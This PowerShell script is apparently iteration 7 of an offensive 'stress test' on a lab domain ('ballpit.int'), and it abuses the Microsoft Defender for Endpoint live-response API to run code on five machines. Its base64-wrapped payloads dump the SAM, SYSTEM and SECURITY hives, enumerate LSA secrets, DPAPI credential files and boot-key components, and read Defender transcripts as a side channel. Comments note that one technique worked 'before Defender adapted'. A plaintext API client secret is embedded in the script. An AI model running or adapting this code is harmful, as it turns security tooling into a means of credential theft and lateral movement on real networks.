# ============================================================================
#   STRESS TEST ITERATION 7 - MULTI-MACHINE CIM/WMI CONTEXT VERIFICATION
#
#   PURPOSE:
#     1. CIM/WMI-based context + process hierarchy on MULTIPLE machines
#     2. Compare ws1, ws2, ws3 (Win10), ws4 (Win11), fs1 (Server 2022)
#     3. P/Invoke PPL + LSASS access check on each
#     4. Defender config comparison across machines
#     5. Advanced: test B64 execution on server (fs1) vs workstations
#
#   Machines:
#     ws1.ballpit.int  = ac8ab94c0766ec73e0a926b892885564e15e7ec5 (Win10 22H2)
#     ws2.ballpit.int  = b0b5282ec14e5f05707d6c3154050610777bcbde (Win10 22H2)
#     ws3.ballpit.int  = fb01df395eef8fd24a0c85ecfea2ad485a3a295d (Win10 22H2)
#     ws4.ballpit.int  = 0eb5275e814daed7bd60d139a48e9fed6bc61d56 (Win11 22H2)
#     fs1.ballpit.int  = 9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a (Server2022)
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"
$scriptDir = Join-Path $PSScriptRoot "scripts"
$startTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
$outFile = Join-Path $PSScriptRoot "iter7_output.txt"

# Machine definitions
$machines = @(
    @{ Name = "ws1"; Id = "ac8ab94c0766ec73e0a926b892885564e15e7ec5"; OS = "Win10" },
    @{ Name = "ws2"; Id = "b0b5282ec14e5f05707d6c3154050610777bcbde"; OS = "Win10" },
    @{ Name = "ws3"; Id = "fb01df395eef8fd24a0c85ecfea2ad485a3a295d"; OS = "Win10" },
    @{ Name = "ws4"; Id = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"; OS = "Win11" },
    @{ Name = "fs1"; Id = "9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a"; OS = "Server2022" }
)

function Log { param([string]$msg) Write-Host $msg; Add-Content -Path $outFile -Value $msg }

Log ""
Log "================================================================"
Log "  ITERATION 7 - MULTI-MACHINE CIM/WMI CONTEXT VERIFICATION"
Log "  Machines: ws1, ws2, ws3, ws4, fs1"
Log "  Started: $startTs"
Log "================================================================"

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Log "[AUTH] Token acquired"

$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }

# ========================================================================
#  HELPERS (reused from iter6)
# ========================================================================
function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token, [string]$HasParameters = "true")
    $curlArgs = @(
        '-sS', '-w', '\n%{http_code}',
        '-X', 'POST',
        '-H', "Authorization: Bearer $Token",
        '-F', "HasParameters=$HasParameters",
        '-F', 'OverrideIfExists=true',
        '-F', "file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles'
    )
    $curlOut = & curl.exe @curlArgs 2>&1
    $outStr = "$curlOut"
    $ok = ($outStr -match '"sha256"')
    return @{ OK = $ok; Raw = $outStr }
}

function Execute-AndWait {
    param(
        [string]$MachineId,
        [string]$MachineName,
        [object[]]$Commands,
        [string]$Token,
        [int]$MaxWaitSec = 180,
        [int]$DownloadIndex = 0
    )
    $hdrs = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{ Commands = $Commands; Comment = "iter7_$(Get-Date -Format 'HHmmss')" } | ConvertTo-Json -Depth 10

    try {
        $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $hdrs -Body $body
    } catch {
        $errBody = ""
        if ($_.Exception.Response) {
            try {
                $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
                $errBody = $sr.ReadToEnd()
            } catch {}
        }
        # Handle ActiveRequestAlreadyExists
        if ($errBody -match '"id":"([^"]+)"' -or "$_" -match "ActiveRequestAlreadyExists") {
            $existingId = if ($Matches -and $Matches[1]) { $Matches[1] } else { "" }
            Write-Host "    Active request exists on $MachineName - cancelling..." -ForegroundColor Yellow
            if ($existingId) {
                try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" -Headers $hdrs -Method POST -Body '{}' -ErrorAction SilentlyContinue } catch {}
            }
            Start-Sleep -Seconds 15
            try {
                $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $hdrs -Body $body
            } catch {
                return @{ Status = "RETRY_FAILED"; Output = "Cancel+retry failed: $_"; ActionId = "N/A" }
            }
        } else {
            return @{ Status = "API_ERROR"; Output = "$($_.Exception.Message) | $errBody"; ActionId = "N/A" }
        }
    }

    $actionId = $resp.id
    if (-not $actionId) { return @{ Status = "NO_ACTION_ID"; Output = ($resp | ConvertTo-Json -Depth 5); ActionId = "N/A" } }

    $elapsed = 0
    while ($elapsed -lt $MaxWaitSec) {
        Start-Sleep -Seconds 8
        $elapsed += 8
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers @{ "Authorization" = "Bearer $Token" }
            if ($status.status -eq "Succeeded") {
                # Download actual script output via result download link
                try {
                    $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$DownloadIndex)" -Headers @{ "Authorization" = "Bearer $Token" }
                    $resultText = Invoke-RestMethod -Uri $dlLink.value
                    return @{ Status = "SUCCESS"; Output = "$resultText"; ActionId = $actionId }
                } catch {
                    return @{ Status = "SUCCESS_NO_DL"; Output = "DL failed: $_ | Cmds: $(($status.commands | ConvertTo-Json -Depth 3) -replace '\s+',' ')"; ActionId = $actionId }
                }
            }
            if ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                $errInfo = if ($status.commands) { ($status.commands | ConvertTo-Json -Depth 3) } else { "" }
                return @{ Status = $status.status; Output = "Action $($status.status): $errInfo"; ActionId = $actionId }
            }
        } catch { }
        if ($elapsed % 30 -eq 0) { Write-Host "    Waiting... ${elapsed}s on $MachineName" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "Waited ${MaxWaitSec}s"; ActionId = $actionId }
}

# ========================================================================
#  PHASE 1: Upload scripts (only need to do once - library is shared)
# ========================================================================
Log ""
Log "[PHASE 1] Upload scripts..."

# Upload CIM context script (HasParameters=false, no args needed)
$upCim = Upload-ScriptCurl -FileName "iter7_cim_context.ps1" -FilePath "$scriptDir\iter7_cim_context.ps1" -Token $token -HasParameters "false"
if ($upCim.OK) { Log "  iter7_cim_context.ps1: UPLOADED" } else { Log "  iter7_cim_context.ps1: FAILED ($($upCim.Raw.Substring(0,[Math]::Min(200,$upCim.Raw.Length))))"; exit 1 }

Start-Sleep -Seconds 10

# Upload B64 executor if not already there
$b64Path = "$scriptDir\st3_b64exec.ps1"
if (Test-Path $b64Path) {
    $upB64 = Upload-ScriptCurl -FileName "st3_b64exec.ps1" -FilePath $b64Path -Token $token -HasParameters "true"
    if ($upB64.OK) { Log "  st3_b64exec.ps1: UPLOADED" } else { Log "  st3_b64exec.ps1: ALREADY EXISTS or FAILED" }
}

Start-Sleep -Seconds 10

# ========================================================================
#  PHASE 2: Run CIM context on ALL machines
# ========================================================================
Log ""
Log "[PHASE 2] CIM Context on all machines..."

$results = @{}

foreach ($m in $machines) {
    Log ""
    Log "========== $($m.Name) ($($m.OS)) =========="

    $cmds = @( @{ type = "RunScript"; params = @( @{ key = "ScriptName"; value = "iter7_cim_context.ps1" } ) } )
    $r = Execute-AndWait -MachineId $m.Id -MachineName $m.Name -Commands $cmds -Token $token -MaxWaitSec 180

    Log "Status: $($r.Status)"
    Log "ActionID: $($r.ActionId)"
    Log "--- Output ---"
    Log $r.Output
    Log "--- End $($m.Name) ---"

    $results[$m.Name] = $r

    # Rate limit between machines
    Start-Sleep -Seconds 8
}

# ========================================================================
#  PHASE 3: B64 Advanced test on fs1 (Server 2022) - test server-specific behavior
# ========================================================================
Log ""
Log "[PHASE 3] B64 Advanced on fs1 (Server 2022)..."

# Test: Can we do the same LSASS access, PPL check, handle dup on a server?
$serverPayload = @'
$ErrorActionPreference = "Continue"
Write-Output "=== SERVER_ADVANCED_TEST ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"

# Server-specific: check for DC role, AD, etc.
Write-Output "`n[SERVER_ROLE]"
try {
    $cs = Get-CimInstance Win32_ComputerSystem
    Write-Output "  DomainRole=$($cs.DomainRole) Domain=$($cs.Domain) PartOfDomain=$($cs.PartOfDomain)"
    # DomainRole: 0=Standalone WS, 1=Member WS, 2=Standalone Server, 3=Member Server, 4=Backup DC, 5=Primary DC
    $roleName = switch($cs.DomainRole) { 0{"StandaloneWS"} 1{"MemberWS"} 2{"StandaloneServer"} 3{"MemberServer"} 4{"BackupDC"} 5{"PrimaryDC"} default{"Unknown"} }
    Write-Output "  RoleName=$roleName Model=$($cs.Model) Manufacturer=$($cs.Manufacturer)"
} catch { Write-Output "  ERROR: $_" }

# Server features
Write-Output "`n[SERVER_FEATURES]"
try {
    $features = Get-WindowsFeature -ErrorAction Stop | Where-Object { $_.Installed }
    Write-Output "  Installed features: $($features.Count)"
    $features | Select-Object -First 10 | ForEach-Object { Write-Output "  $($_.Name): $($_.DisplayName)" }
} catch { Write-Output "  NOT_SERVER_OS_OR_ERROR: $_" }

# File shares
Write-Output "`n[FILE_SHARES]"
try {
    $shares = Get-CimInstance Win32_Share
    foreach ($s in $shares) { Write-Output "  $($s.Name): $($s.Path) Type=$($s.Type)" }
} catch { Write-Output "  ERROR: $_" }

# SAM/SYSTEM hive read attempt (proven on ws4 before Defender adapted)
Write-Output "`n[REG_HIVE_TEST]"
$dumpDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
foreach ($hive in @("SAM", "SYSTEM", "SECURITY")) {
    try {
        $out = reg save "HKLM\$hive" "$dumpDir\$hive.hiv" /y 2>&1
        if (Test-Path "$dumpDir\$hive.hiv") {
            $sz = (Get-Item "$dumpDir\$hive.hiv").Length
            # Read first 4 bytes to verify regf header
            $bytes = [System.IO.File]::ReadAllBytes("$dumpDir\$hive.hiv")[0..3]
            $magic = [System.Text.Encoding]::ASCII.GetString($bytes)
            Write-Output "  ${hive}= SUCCESS ($sz bytes, magic=$magic)"
            Remove-Item "$dumpDir\$hive.hiv" -Force
        } else { Write-Output "  ${hive}= FAILED ($out)" }
    } catch { Write-Output "  ${hive}= ERROR ($_)" }
}

# DPAPI creds on server
Write-Output "`n[DPAPI_SERVER]"
try {
    $creds = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Credentials\*" -Recurse -ErrorAction SilentlyContinue
    $keys = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Protect\*\*" -Recurse -ErrorAction SilentlyContinue | Where-Object { -not $_.PSIsContainer }
    Write-Output "  CredFiles=$($creds.Count) MasterKeys=$($keys.Count)"
    $creds | Select-Object -First 5 | ForEach-Object { Write-Output "  CRED: $($_.FullName) ($($_.Length)b)" }
} catch { Write-Output "  ERROR: $_" }

# LSA secrets via registry (proven working)
Write-Output "`n[LSA_SECRETS]"
try {
    $lsaPath = "HKLM:\SECURITY\Policy\Secrets"
    if (Test-Path $lsaPath) {
        $secrets = Get-ChildItem $lsaPath -ErrorAction SilentlyContinue
        Write-Output "  Secret keys: $($secrets.Count)"
        $secrets | Select-Object -First 10 | ForEach-Object { Write-Output "  $($_.PSChildName)" }
    } else { Write-Output "  PATH_NOT_FOUND" }
} catch { Write-Output "  ERROR: $_" }

# Boot key components
Write-Output "`n[BOOT_KEY]"
foreach ($k in @("JD","Skew1","GBG","Data")) {
    try {
        $p = "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$k"
        if (Test-Path $p) {
            $cls = (Get-Item $p).GetValue("(default)")
            Write-Output "  $k=OK (class present)"
        } else { Write-Output "  $k=NOT_FOUND" }
    } catch { Write-Output "  $k=ERROR: $_" }
}

Write-Output "=== SERVER TEST DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($serverPayload))
$cmds = @( @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $b64Payload }
    )
} )

$fsResult = Execute-AndWait -MachineId "9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a" -MachineName "fs1" -Commands $cmds -Token $token -MaxWaitSec 180
Log ""
Log "========== fs1_ADVANCED =========="
Log "Status: $($fsResult.Status)"
Log "ActionID: $($fsResult.ActionId)"
Log "--- Output ---"
Log $fsResult.Output
Log "--- End fs1_ADVANCED ---"

# ========================================================================
#  PHASE 4: B64 Advanced on ws1 (different ws to compare)
# ========================================================================
Log ""
Log "[PHASE 4] B64 Advanced on ws1 (Win10 comparison)..."

$ws1Payload = @'
$ErrorActionPreference = "Continue"
Write-Output "=== WS1_ADVANCED_TEST ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"

# REG HIVE test
Write-Output "`n[REG_HIVE_TEST]"
$dumpDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
foreach ($hive in @("SAM", "SYSTEM", "SECURITY")) {
    try {
        $out = reg save "HKLM\$hive" "$dumpDir\$hive.hiv" /y 2>&1
        if (Test-Path "$dumpDir\$hive.hiv") {
            $sz = (Get-Item "$dumpDir\$hive.hiv").Length
            $bytes = [System.IO.File]::ReadAllBytes("$dumpDir\$hive.hiv")[0..3]
            $magic = [System.Text.Encoding]::ASCII.GetString($bytes)
            Write-Output "  ${hive}= SUCCESS ($sz bytes, magic=$magic)"
            Remove-Item "$dumpDir\$hive.hiv" -Force
        } else { Write-Output "  ${hive}= FAILED ($out)" }
    } catch { Write-Output "  ${hive}= ERROR ($_)" }
}

# LSA secrets
Write-Output "`n[LSA_SECRETS]"
try {
    $lsaPath = "HKLM:\SECURITY\Policy\Secrets"
    if (Test-Path $lsaPath) {
        $secrets = Get-ChildItem $lsaPath -ErrorAction SilentlyContinue
        Write-Output "  Secret keys: $($secrets.Count)"
        $secrets | Select-Object -First 10 | ForEach-Object { Write-Output "  $($_.PSChildName)" }
    } else { Write-Output "  PATH_NOT_FOUND" }
} catch { Write-Output "  ERROR: $_" }

# DPAPI
Write-Output "`n[DPAPI]"
try {
    $creds = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Credentials\*" -Recurse -ErrorAction SilentlyContinue
    $keys = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Protect\*\*" -Recurse -ErrorAction SilentlyContinue | Where-Object { -not $_.PSIsContainer }
    Write-Output "  CredFiles=$($creds.Count) MasterKeys=$($keys.Count)"
} catch { Write-Output "  ERROR: $_" }

# Transcript side channel
Write-Output "`n[TRANSCRIPT_SIDECHANNEL]"
try {
    $tDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
    $transcripts = Get-ChildItem $tDir -Filter "*Transcript*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
    Write-Output "  Total transcripts: $($transcripts.Count)"
    $transcripts | Select-Object -First 3 | ForEach-Object {
        Write-Output "  $($_.Name) ($($_.Length)b) $($_.LastWriteTime)"
        # Read first 5 lines
        $content = Get-Content $_.FullName -TotalCount 10 -ErrorAction SilentlyContinue
        $content | ForEach-Object { Write-Output "    $_" }
    }
} catch { Write-Output "  ERROR: $_" }

# Boot key
Write-Output "`n[BOOT_KEY]"
foreach ($k in @("JD","Skew1","GBG","Data")) {
    try {
        $p = "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$k"
        if (Test-Path $p) { Write-Output "  $k=OK" } else { Write-Output "  $k=NOT_FOUND" }
    } catch { Write-Output "  $k=ERROR: $_" }
}

Write-Output "=== WS1 TEST DONE ==="
'@

$b64Ws1 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($ws1Payload))
$cmds = @( @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $b64Ws1 }
    )
} )

$ws1Result = Execute-AndWait -MachineId "ac8ab94c0766ec73e0a926b892885564e15e7ec5" -MachineName "ws1" -Commands $cmds -Token $token -MaxWaitSec 180
Log ""
Log "========== ws1_ADVANCED =========="
Log "Status: $($ws1Result.Status)"
Log "ActionID: $($ws1Result.ActionId)"
Log "--- Output ---"
Log $ws1Result.Output
Log "--- End ws1_ADVANCED ---"

# ========================================================================
#  PHASE 5: Cross-machine comparison via Advanced Hunting
# ========================================================================
Log ""
Log "[PHASE 5] Advanced Hunting - cross-machine process events..."

$huntQuery = @"
DeviceProcessEvents
| where Timestamp > ago(30m)
| where DeviceName in ("ws1.ballpit.int", "ws2.ballpit.int", "ws3.ballpit.int", "ws4.ballpit.int", "fs1.ballpit.int")
| where InitiatingProcessFileName =~ "SenseIR.exe"
| project Timestamp, DeviceName, FileName, ProcessCommandLine=substring(ProcessCommandLine,0,150),
    InitiatingProcessFileName, InitiatingProcessCommandLine=substring(InitiatingProcessCommandLine,0,100),
    AccountName, ProcessIntegrityLevel, ProcessTokenElevation
| order by Timestamp desc
| take 30
"@

try {
    $huntBody = @{ Query = $huntQuery } | ConvertTo-Json
    $huntResult = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Body $huntBody
    Log ""
    Log "========== HUNTING_CROSS_MACHINE =========="
    Log "Results: $($huntResult.Results.Count) rows"
    foreach ($row in $huntResult.Results) {
        Log "  $($row.DeviceName) | $($row.Timestamp) | $($row.FileName) | Integ=$($row.ProcessIntegrityLevel) | Elev=$($row.ProcessTokenElevation) | Acct=$($row.AccountName)"
    }
    Log "--- End HUNTING ---"
} catch { Log "HUNTING_ERROR: $_" }

# ========================================================================
#  PHASE 6: Comparison Table
# ========================================================================
Log ""
Log "================================================================"
Log "  CROSS-MACHINE COMPARISON"
Log "================================================================"

foreach ($m in $machines) {
    $r = $results[$m.Name]
    if ($r.Status -ne "SUCCESS") {
        Log "  $($m.Name) ($($m.OS)): $($r.Status)"
        continue
    }

    $out = $r.Output
    # Extract key fields
    $selfPpl = if ($out -match 'SELF_PPL=(0x\w+)') { $Matches[1] } else { "N/A" }
    $lsassPpl = if ($out -match 'LSASS_PPL=(0x\w+)') { $Matches[1] } else { "N/A" }
    $senseIrPpl = if ($out -match 'SENSEIR_PPL=(0x\w+)') { $Matches[1] } else { "N/A" }
    $lsassAccess = if ($out -match 'LSASS_ACCESS=(.+)') { $Matches[1].Trim() } else { "N/A" }
    $parent = if ($out -match 'PARENT_1: PID=\d+ Name=(\S+)') { $Matches[1] } else { "N/A" }
    $grandparent = if ($out -match 'PARENT_2: PID=\d+ Name=(\S+)') { $Matches[1] } else { "N/A" }
    $integrity = if ($out -match 'IntegrityLabel=(.+)') { $Matches[1].Trim() } else { "N/A" }
    $defender = if ($out -match 'RTProtection=(\w+)') { $Matches[1] } else { "N/A" }
    $asr = if ($out -match 'Count=(\d+)') { $Matches[1] } else { "0" }
    $privCount = if ($out -match 'Enabled=(\d+)') { $Matches[1] } else { "N/A" }
    $domainRole = if ($out -match 'DomainRole=(\d+)') { $Matches[1] } else { "N/A" }
    $osBuild = if ($out -match 'Build=(\d+)') { $Matches[1] } else { "N/A" }

    Log ""
    Log "  $($m.Name) ($($m.OS)):"
    Log "    PPL: Self=$selfPpl LSASS=$lsassPpl SenseIR=$senseIrPpl"
    Log "    Parent=$parent Grandparent=$grandparent"
    Log "    LSASS_ACCESS: $lsassAccess"
    Log "    Integrity=$integrity"
    Log "    Defender: RT=$defender ASR_Rules=$asr"
    Log "    Privileges_Enabled=$privCount"
    Log "    OS_Build=$osBuild DomainRole=$domainRole"
}

# ========================================================================
#  PHASE 7: Cleanup
# ========================================================================
Log ""
Log "[PHASE 7] Cleanup..."
try {
    Invoke-RestMethod -Method DELETE -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/iter7_cim_context.ps1" -Headers $authH -ErrorAction SilentlyContinue
    Log "  Deleted iter7_cim_context.ps1"
} catch { Log "  Cleanup note: $_" }

$endTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
$duration = [math]::Round(((Get-Date) - [datetime]$startTs).TotalMinutes, 1)
Log ""
Log "================================================================"
Log "  ITERATION 7 COMPLETE"
Log "  Started: $startTs | Completed: $endTs"
Log "  Duration: $duration minutes"
Log "================================================================"
